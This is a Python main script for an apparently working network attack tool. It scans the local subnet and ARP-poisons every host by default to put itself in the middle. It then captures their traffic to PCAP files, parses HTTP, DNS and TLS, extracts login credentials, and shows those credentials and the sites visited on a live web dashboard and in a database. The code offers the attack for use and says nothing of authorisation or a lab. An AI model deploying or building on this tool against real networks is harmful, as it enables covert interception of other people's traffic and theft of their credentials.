#!/usr/bin/env python3
"""
Network Sniffing Tool - Main Application

A modular network sniffing tool for network discovery, ARP poisoning,
packet capture, and traffic analysis with a web dashboard.
"""
import os
import sys
import time
import signal
import logging
import threading
import argparse
from typing import Dict, List, Optional, Set, Tuple, Any
from scapy.all import IP, TCP, UDP

# Add the current directory to the Python path
sys.path.insert(0, os.path.abspath(os.path.dirname(__file__)))

# Import modules
from utils.common import load_config, setup_logging, get_interface_info, get_default_gateway, get_subnet, ensure_directory
from discovery.arp_scan import ARPScanner
from discovery.network_map import NetworkMap
from mitm.poison import ARPPoisoner
from mitm.restore import ARPRestorer
from capture.sniffer import PacketSniffer
from capture.writer import PCAPWriter
from parser.http_parser import HTTPParser
from parser.dns_parser import DNSParser
from parser.tls_parser import TLSParser
from analysis.traffic_analyzer import TrafficAnalyzer
from dashboard.app import Dashboard
from storage.database import DatabaseStorage

# Global variables
running = True
dashboard_thread = None

def signal_handler(sig, frame):
    """
    Handle signals (e.g., Ctrl+C).
    """
    global running
    print("\nShutting down...")
    running = False

def parse_packet(packet, parsers, pcap_writer, dashboard, traffic_analyzer=None, db_storage=None):
    """
    Parse packet and update dashboard, traffic analyzer, and database.

    Args:
        packet: Packet to parse
        parsers: List of parsers
        pcap_writer: PCAP writer
        dashboard: Dashboard
        traffic_analyzer: Traffic analyzer (optional)
        db_storage: Database storage (optional)
    """
    # Write packet to PCAP file
    if pcap_writer:
        pcap_writer.write_packet(packet)

    # Create a basic packet info for raw packets
    basic_info = None
    try:
        if packet.haslayer(IP):
            # Create a unique ID for the packet
            packet_id = int(time.time() * 1000) % 1000000

            # Extract basic packet info
            basic_info = {
                'id': packet_id,
                'timestamp': time.time(),
                'src_ip': packet[IP].src,
                'dst_ip': packet[IP].dst,
                'length': len(packet),
                'type': 'raw'
            }

            # Add protocol details
            if packet.haslayer(TCP):
                basic_info['src_port'] = packet[TCP].sport
                basic_info['dst_port'] = packet[TCP].dport
                basic_info['protocol'] = 'TCP'
                basic_info['tcp_flags'] = {
                    'FIN': packet[TCP].flags & 0x01,
                    'SYN': packet[TCP].flags & 0x02,
                    'RST': packet[TCP].flags & 0x04,
                    'PSH': packet[TCP].flags & 0x08,
                    'ACK': packet[TCP].flags & 0x10,
                    'URG': packet[TCP].flags & 0x20,
                    'ECE': packet[TCP].flags & 0x40,
                    'CWR': packet[TCP].flags & 0x80
                }

                # Identify common protocols
                if basic_info['dst_port'] == 80 or basic_info['src_port'] == 80:
                    basic_info['service'] = 'HTTP'
                elif basic_info['dst_port'] == 443 or basic_info['src_port'] == 443:
                    basic_info['service'] = 'HTTPS'
                elif basic_info['dst_port'] == 22 or basic_info['src_port'] == 22:
                    basic_info['service'] = 'SSH'
                elif basic_info['dst_port'] == 21 or basic_info['src_port'] == 21:
                    basic_info['service'] = 'FTP'

            elif packet.haslayer(UDP):
                basic_info['src_port'] = packet[UDP].sport
                basic_info['dst_port'] = packet[UDP].dport
                basic_info['protocol'] = 'UDP'

                # Identify common protocols
                if basic_info['dst_port'] == 53 or basic_info['src_port'] == 53:
                    basic_info['service'] = 'DNS'
                elif basic_info['dst_port'] == 67 or basic_info['dst_port'] == 68:
                    basic_info['service'] = 'DHCP'

            # Emit basic packet info to dashboard
            if dashboard and basic_info:
                dashboard.socketio.emit('packet_update', basic_info)

            # Add packet to traffic analyzer
            if traffic_analyzer and basic_info:
                traffic_analyzer.add_packet(basic_info)

            # Store packet in database
            if db_storage and basic_info:
                db_storage.add_traffic(basic_info)
    except Exception as e:
        logging.debug(f"Error extracting basic packet info: {e}")

    # Parse packet with each parser
    for parser in parsers:
        result = parser.parse_packet(packet)
        if result:
            # Add timestamp and packet ID if not present
            result['timestamp'] = time.time()
            if basic_info:
                result['id'] = basic_info.get('id')

            # Update dashboard
            if dashboard:
                # Add to traffic history
                dashboard.add_traffic(result)

                # Emit real-time update
                dashboard.socketio.emit('packet_update', result)

                # Handle specific result types
                if result['type'] == 'http_request' and result.get('host') and result.get('url'):
                    site_info = {
                        'host': result['host'],
                        'url': result['url'],
                        'method': result['method'],
                        'timestamp': result['timestamp'],
                        'src_ip': result.get('src_ip')
                    }
                    dashboard.add_visited_site(site_info)
                    dashboard.socketio.emit('site_update', site_info)

                    # Store visited site in database
                    if db_storage:
                        db_storage.add_visited_site(site_info)

                elif result['type'] == 'tls_handshake' and result.get('sni'):
                    site_info = {
                        'host': result['sni'],
                        'url': '/',
                        'method': 'TLS',
                        'timestamp': result['timestamp'],
                        'src_ip': result.get('src_ip')
                    }
                    dashboard.add_visited_site(site_info)
                    dashboard.socketio.emit('site_update', site_info)

                    # Store visited site in database
                    if db_storage:
                        db_storage.add_visited_site(site_info)

                # Handle credentials
                if result.get('credentials'):
                    cred = result['credentials']
                    cred['host'] = result.get('host', '')
                    cred['timestamp'] = result['timestamp']
                    cred['protocol'] = result.get('type', '').split('_')[0].upper()
                    cred['source'] = f"{result.get('src_ip')}:{result.get('src_port', '')}"

                    dashboard.add_credential(cred)
                    dashboard.socketio.emit('credential_update', cred)

                    # Store credential in database
                    if db_storage:
                        db_storage.add_credential(cred)

            # Store parsed packet in database
            if db_storage:
                db_storage.add_traffic(result)

def run_dashboard(dashboard):
    """
    Run dashboard in a separate thread.

    Args:
        dashboard: Dashboard instance
    """
    dashboard.start()

def main():
    """
    Main function.
    """
    global running, dashboard_thread

    # Parse command line arguments
    parser = argparse.ArgumentParser(description='Network Sniffing Tool')
    parser.add_argument('-c', '--config', default='config.yaml', help='Path to configuration file')
    parser.add_argument('-i', '--interface', help='Network interface to use')
    parser.add_argument('-t', '--target', help='Target subnet (e.g., 192.168.1.0/24)')
    parser.add_argument('-g', '--gateway', help='Gateway IP address')
    parser.add_argument('--no-mitm', action='store_true', help='Disable ARP poisoning')
    parser.add_argument('--no-capture', action='store_true', help='Disable packet capture')
    parser.add_argument('--no-dashboard', action='store_true', help='Disable web dashboard')
    parser.add_argument('--ssl', action='store_true', help='Enable SSL/TLS for the dashboard')
    args = parser.parse_args()

    # Load configuration
    config = load_config(args.config)

    # Override configuration with command line arguments
    if args.interface:
        config['network']['interface'] = args.interface
    if args.target:
        config['network']['target_subnet'] = args.target
    if args.gateway:
        config['network']['gateway_ip'] = args.gateway
    if args.no_mitm:
        config['mitm']['enabled'] = False
    if args.no_capture:
        config['capture']['enabled'] = False
    if args.no_dashboard:
        config['dashboard']['enabled'] = False
    if args.ssl:
        config['dashboard']['ssl']['enabled'] = True

    # Set up logging
    logger = setup_logging(config)
    logger.info("Starting Network Sniffing Tool")

    # Set up signal handler
    signal.signal(signal.SIGINT, signal_handler)

    # Auto-detect network settings if not specified
    network_config = config.get('network', {})
    interface = network_config.get('interface')

    if not interface:
        # Get default gateway
        gateway_info = get_default_gateway()
        if gateway_info:
            interface = gateway_info.get('interface')
            if not network_config.get('gateway_ip'):
                config['network']['gateway_ip'] = gateway_info.get('ip')

    if not interface:
        logger.error("Could not auto-detect network interface")
        return 1

    # Get interface information
    interface_info = get_interface_info(interface)
    if not interface_info:
        logger.error(f"Could not get information for interface {interface}")
        return 1

    # Set interface in config
    config['network']['interface'] = interface

    # Auto-detect subnet if not specified
    if not network_config.get('target_subnet'):
        if 'ip' in interface_info and 'netmask' in interface_info:
            subnet = get_subnet(interface_info['ip'], interface_info['netmask'])
            config['network']['target_subnet'] = subnet

    # Auto-detect gateway IP if not specified
    if not network_config.get('gateway_ip'):
        gateway_info = get_default_gateway()
        if gateway_info:
            config['network']['gateway_ip'] = gateway_info.get('ip')

    # Log network settings
    logger.info(f"Using interface: {interface} ({interface_info.get('mac')})")
    logger.info(f"IP address: {interface_info.get('ip')}")
    logger.info(f"Target subnet: {config['network'].get('target_subnet')}")
    logger.info(f"Gateway IP: {config['network'].get('gateway_ip')}")

    # Create directories
    if config.get('capture', {}).get('save_pcap', True):
        ensure_directory(config.get('capture', {}).get('pcap_dir', './pcaps'))
    if config.get('parser', {}).get('save_extracted', True):
        ensure_directory(config.get('parser', {}).get('extract_dir', './extracted'))

    # Initialize components
    components = {}

    # Initialize database storage if enabled
    if config.get('storage', {}).get('database', {}).get('enabled', True):
        db_storage = DatabaseStorage(config)
        db_storage.start()
        components['db_storage'] = db_storage
        logger.info("Started database storage")
    else:
        db_storage = None

    # Initialize ARP scanner
    scanner = ARPScanner(
        interface=interface,
        timeout=network_config.get('scan_timeout', 2.0)
    )
    components['scanner'] = scanner

    # Initialize network map
    network_map = NetworkMap(config, scanner)
    components['network_map'] = network_map

    # Initialize ARP poisoner if enabled
    if config.get('mitm', {}).get('enabled', True):
        poisoner = ARPPoisoner(
            interface=interface,
            attacker_mac=interface_info.get('mac')
        )
        components['poisoner'] = poisoner

        # Set gateway
        gateway_ip = config['network'].get('gateway_ip')
        if gateway_ip:
            # Get gateway MAC address
            gateway_hosts = scanner.scan(gateway_ip + '/32')
            gateway_mac = gateway_hosts.get(gateway_ip)

            if gateway_mac:
                poisoner.set_gateway(gateway_ip, gateway_mac)
                logger.info(f"Set gateway: {gateway_ip} ({gateway_mac})")
            else:
                # Try to get the gateway MAC using ARP scan with a longer timeout
                logger.info(f"Retrying to get MAC address for gateway {gateway_ip} with longer timeout")
                gateway_hosts = scanner.scan(gateway_ip + '/32', timeout=5.0)
                gateway_mac = gateway_hosts.get(gateway_ip)

                if gateway_mac:
                    poisoner.set_gateway(gateway_ip, gateway_mac)
                    logger.info(f"Set gateway: {gateway_ip} ({gateway_mac})")
                else:
                    logger.error(f"Could not get MAC address for gateway {gateway_ip}")
        else:
            # Try to auto-detect gateway
            logger.info("Gateway IP not set, trying to auto-detect")
            gateway_info = get_default_gateway()
            if gateway_info and gateway_info.get('ip'):
                gateway_ip = gateway_info.get('ip')
                config['network']['gateway_ip'] = gateway_ip

                # Get gateway MAC address
                gateway_hosts = scanner.scan(gateway_ip + '/32', timeout=5.0)
                gateway_mac = gateway_hosts.get(gateway_ip)

                if gateway_mac:
                    poisoner.set_gateway(gateway_ip, gateway_mac)
                    logger.info(f"Auto-detected and set gateway: {gateway_ip} ({gateway_mac})")
                else:
                    logger.error(f"Could not get MAC address for auto-detected gateway {gateway_ip}")
            else:
                logger.error("Could not auto-detect gateway IP")

    # Initialize packet sniffer if enabled
    if config.get('capture', {}).get('enabled', True):
        sniffer = PacketSniffer(interface=interface)
        components['sniffer'] = sniffer

        # Set BPF filter
        bpf_filter = config.get('capture', {}).get('bpf_filter', '')
        if bpf_filter:
            sniffer.set_bpf_filter(bpf_filter)

        # Initialize PCAP writer if enabled
        if config.get('capture', {}).get('save_pcap', True):
            pcap_writer = PCAPWriter(
                output_dir=config.get('capture', {}).get('pcap_dir', './pcaps'),
                rotate_interval=config.get('capture', {}).get('rotate_interval', 3600),
                max_files=config.get('capture', {}).get('max_pcap_files', 24)
            )
            components['pcap_writer'] = pcap_writer
        else:
            pcap_writer = None

        # Initialize parsers
        parsers = []

        if config.get('parser', {}).get('http', True):
            http_parser = HTTPParser(
                extract_credentials=config.get('parser', {}).get('credentials', True)
            )
            parsers.append(http_parser)
            components['http_parser'] = http_parser

        if config.get('parser', {}).get('dns', True):
            dns_parser = DNSParser()
            parsers.append(dns_parser)
            components['dns_parser'] = dns_parser

        if config.get('parser', {}).get('tls', True):
            tls_parser = TLSParser()
            parsers.append(tls_parser)
            components['tls_parser'] = tls_parser

        # Initialize traffic analyzer
        if config.get('analysis', {}).get('enabled', True):
            traffic_analyzer = TrafficAnalyzer(config)
            components['traffic_analyzer'] = traffic_analyzer

    # Initialize dashboard if enabled
    if config.get('dashboard', {}).get('enabled', True):
        # Pass components to dashboard
        dashboard = Dashboard(config)
        components['dashboard'] = dashboard

        # Make components available to dashboard
        dashboard.app.config['components'] = components

        # Start dashboard in a separate thread
        dashboard_thread = threading.Thread(
            target=run_dashboard,
            args=(dashboard,),
            daemon=True
        )
        dashboard_thread.start()

        # Log dashboard URL with correct protocol
        protocol = "https" if config.get('dashboard', {}).get('ssl', {}).get('enabled', False) else "http"
        logger.info(f"Started dashboard on {protocol}://{dashboard.host}:{dashboard.port}")
    else:
        dashboard = None

    try:
        # Start network scanning
        network_map.start_scanning(interval=30)
        logger.info("Started network scanning")

        # Start ARP poisoning if enabled
        if 'poisoner' in components:
            # Scan network to find hosts
            subnet = config['network'].get('target_subnet')
            if subnet:
                hosts = scanner.scan(subnet)
                logger.info(f"Found {len(hosts)} hosts on subnet {subnet}")

                # Add targets
                mitm_config = config.get('mitm', {})
                targets = mitm_config.get('targets', [])
                exclude = mitm_config.get('exclude', [])

                if targets:
                    # Add specific targets
                    for target_ip in targets:
                        if target_ip in hosts:
                            poisoner.add_target(target_ip, hosts[target_ip])
                else:
                    # Add all hosts except excluded ones
                    for ip, mac in hosts.items():
                        if ip not in exclude and ip != config['network'].get('gateway_ip'):
                            poisoner.add_target(ip, mac)

                # Start poisoning
                poisoner.start(interval=mitm_config.get('interval', 2.0))
                logger.info("Started ARP poisoning")

        # Start packet capture if enabled
        if 'sniffer' in components:
            # Set packet callback
            traffic_analyzer = components.get('traffic_analyzer')
            db_storage = components.get('db_storage')
            sniffer.set_packet_callback(
                lambda packet: parse_packet(packet, parsers, pcap_writer, dashboard, traffic_analyzer, db_storage)
            )

            # Start PCAP writer if enabled
            if pcap_writer:
                pcap_writer.start()
                logger.info("Started PCAP writer")

            # Start sniffer
            sniffer.start()
            logger.info("Started packet sniffing")

            # Start traffic analyzer if enabled
            if 'traffic_analyzer' in components:
                components['traffic_analyzer'].start()
                logger.info("Started traffic analysis")

        # Main loop
        while running:
            time.sleep(1)

            # Update dashboard with network map
            if dashboard and network_map:
                dashboard.update_hosts(network_map.get_hosts())

                # Update DNS records
                if 'dns_parser' in components:
                    dashboard.update_dns_records(components['dns_parser'].get_domain_ips())

                # Update traffic statistics
                if 'traffic_analyzer' in components:
                    traffic_stats = components['traffic_analyzer'].get_statistics()
                    dashboard.update_traffic_stats(traffic_stats)

                    # Check for anomalies
                    anomalies = components['traffic_analyzer'].get_anomalies()
                    if anomalies:
                        dashboard.update_anomalies(anomalies)
                        # Clear anomalies after updating dashboard
                        components['traffic_analyzer'].clear_anomalies()

    except KeyboardInterrupt:
        pass

    finally:
        # Stop components
        logger.info("Stopping components...")

        # Stop network scanning
        if 'network_map' in components:
            components['network_map'].stop_scanning()

        # Stop packet sniffing
        if 'sniffer' in components:
            components['sniffer'].stop()

        # Stop PCAP writer
        if 'pcap_writer' in components:
            components['pcap_writer'].stop()

        # Stop traffic analyzer
        if 'traffic_analyzer' in components:
            components['traffic_analyzer'].stop()

        # Stop database storage
        if 'db_storage' in components:
            components['db_storage'].stop()

        # Stop ARP poisoning and restore ARP tables
        if 'poisoner' in components:
            poisoner = components['poisoner']
            poisoner.stop()

            # Restore ARP tables
            if 'gateway_ip' in config.get('network', {}) and poisoner.gateway_mac:
                restorer = ARPRestorer(interface)
                with poisoner.lock:
                    targets = poisoner.targets.copy()

                restorer.restore_multiple(
                    targets,
                    config['network']['gateway_ip'],
                    poisoner.gateway_mac
                )
                logger.info("Restored ARP tables")

        logger.info("Shutdown complete")

    return 0

if __name__ == "__main__":
    sys.exit(main())
